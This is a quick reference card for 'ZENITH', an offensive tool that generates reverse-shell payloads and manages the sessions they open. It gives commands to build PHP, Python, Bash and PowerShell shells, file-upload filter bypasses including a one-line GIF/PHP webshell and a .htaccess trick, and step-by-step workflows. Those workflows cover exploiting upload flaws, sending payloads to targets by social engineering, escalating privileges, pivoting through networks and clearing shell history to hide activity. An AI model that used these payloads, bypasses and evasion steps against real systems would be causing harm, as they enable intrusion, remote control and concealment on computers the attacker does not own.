# ZENITH Quick Reference Card

## 🚀 Start ZENITH
```bash
python3 zenith.py
```

## 📋 All Commands

### Main Menu
```
help                                    Show this help
payloads                               Display all payloads
save <lang> <ip> <port> [ext]          Save payload
saveall <ip> <port>                    Save all PHP variants
sessions                               List sessions
interact <session_id>                  Connect to session
kill <session_id>                      Terminate session
killport                               Kill port processes
clear                                  Clear screen
exit                                   Exit ZENITH
```

### During Session Interaction
```
<command>                              Execute command
exit / quit                            Return to menu
bg                                     Background session
stabilize                              Upgrade shell
```

## 🔥 Most Used Payloads

### Generate Single Payload
```bash
save php_system 192.168.1.100 4444
save python 192.168.1.100 4444
save bash 192.168.1.100 4444
save powershell 192.168.1.100 4444
```

### Generate All PHP Bypasses
```bash
saveall 192.168.1.100 4444
```

Creates:
- shell_php_system.php
- shell_php_system.phtml
- shell_php_system.php5
- shell_php_system.php4
- shell_php_system.php3
- shell_php_exec.php
- shell_php_shell_exec.php
- shell_php_passthru.php
- shell_php_popen.php
- shell_php_webshell.php

## 📡 Session Workflow

### Step 1: List Sessions
```bash
zenith> sessions
```

### Step 2: Connect to Session
```bash
zenith> interact abc12345
```

### Step 3: Execute Commands
```bash
zenith[abc12345]> whoami
zenith[abc12345]> id
zenith[abc12345]> cat /etc/passwd
```

### Step 4: Stabilize Shell (Optional)
```bash
zenith[abc12345]> stabilize
```

### Step 5: Exit
```bash
zenith[abc12345]> exit
```

## 🎯 Payload Map

| Need | Command | Notes |
|------|---------|-------|
| PHP Upload | `save php_system ip port` | Try all extensions |
| Python RCE | `save python ip port` | Works with python3 |
| Bash Shell | `save bash ip port` | Works on Linux |
| Windows | `save powershell ip port` | Or python_windows |
| Web App | `save jsp ip port` | Or aspx for .NET |
| Quick Bypass | `saveall ip port` | All PHP variants |

## 🛠️ Bypass Techniques

### Extension Based
```
.php .phtml .php5 .php4 .php3 .phar .inc .phps
```

### Double Extension
```
shell.php.jpg
shell.php.png
shell.php.txt
```

### Null Byte (Old PHP)
```
shell.php%00.jpg
```

### Image Polyglot
```bash
# GIF header + PHP
GIF89a;<?php system($_GET['cmd']); ?>
```

### .htaccess Upload
```apache
AddType application/x-httpd-php .jpg
```

## ⚡ Speed Tips

### Multiple Listeners
```bash
# Terminal 1
python3 zenith.py  # 4444

# Terminal 2
python3 zenith.py  # 5555

# Terminal 3
python3 zenith.py  # 6666
```

### Automated Payload Gen
```bash
for ip in 192.168.1.{1..254}; do
  saveall $ip 4444
done
```

### Export Session IPs
```bash
sessions | grep -oP '\d+\.\d+\.\d+\.\d+'
```

## 🔧 Troubleshooting

### Port in Use
```bash
zenith> killport
# Manual
sudo lsof -ti:4444 | xargs kill -9
```

### Connection Issues
- Check firewall
- Verify network
- Try different payload
- Use stabilize command

### Encoding Problems
- Test locally first
- Use base64 encoding
- Try different language

## 📊 Session Info

Each session shows:
- **ID**: 8-character unique ID
- **Target**: IP:Port of reverse shell
- **Connected**: Time of connection
- **Idle**: Time since last activity
- **Status**: ● (green=active, red=dead)

## 🎓 Common Workflows

### Web App Pentest
1. `saveall 192.168.1.100 4444`
2. Upload all .php variants
3. Trigger via browser
4. `sessions` → `interact [id]`
5. Enumerate → Escalate

### RCE Exploitation
1. `save bash 192.168.1.100 4444`
2. Inject into vulnerable parameter
3. `sessions` → `interact [id]`
4. Deploy post-exploit tools

### Social Engineering
1. `save python 192.168.1.100 4444`
2. Base64 encode
3. Send to target
4. Catch shell

### Physical Access
1. `save bash 192.168.1.100 4444`
2. Execute on compromised system
3. `interact [id]` for control
4. Pivot network

## 🔐 OPSEC Tips

- [ ] Use VPN/Proxy for external work
- [ ] Test payloads locally first
- [ ] Randomize ports
- [ ] Rotate payloads on retry
- [ ] Monitor logs
- [ ] Clean up after done
- [ ] Use encryption (SSL/TLS)
- [ ] Disable command history: `history -c`

## 📝 Logs

All session activity logged to:
```
zenith_logs/session_YYYYMMDD_HHMMSS.log
```

View logs:
```bash
cat zenith_logs/session_*.log
grep "New connection" zenith_logs/*.log
```

## 📚 Examples by Language

### PHP (Web Upload)
```bash
save php_system 10.10.10.10 4444 php
# Upload shell_php_system.php
# Access: http://target/uploads/shell_php_system.php
```

### Python (SSH/Local RCE)
```bash
save python 10.10.10.10 4444
# python3 shell_python.py
```

### Bash (Shell Environment)
```bash
save bash 10.10.10.10 4444
# bash shell_bash.sh
```

### PowerShell (Windows RCE)
```bash
save powershell 10.10.10.10 4444
# powershell -e <base64>
```

### Perl (One-liner)
```bash
save perl 10.10.10.10 4444
# perl shell_perl.pl
```

## 🎯 Real-World Scenario

```bash
# 1. Start ZENITH
python3 zenith.py
[?] Port: 4444

# 2. Generate payloads
zenith> saveall 192.168.1.50 4444
[OK] Saved 11 PHP payloads

# 3. Exploit upload vulnerability
# Upload shell_php_system.phtml to target

# 4. Trigger payload
# curl http://target/upload/shell_php_system.phtml

# 5. Accept connection
[+] New connection from 192.168.1.50:52341 [a1b2c3d4]

# 6. Interact with shell
zenith> interact a1b2c3d4
zenith[a1b2c3d4]> whoami
www-data
zenith[a1b2c3d4]> id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

# 7. Escalate privileges
zenith[a1b2c3d4]> sudo -l
[sudo] password for www-data: 

# Or pivot network
zenith[a1b2c3d4]> nmap -p- 192.168.1.0/24

# 8. Exit when done
zenith[a1b2c3d4]> exit
```

---

**Quick Ref v1.0** | **ZENITH 6.0** | **Updated 2026-08-17**
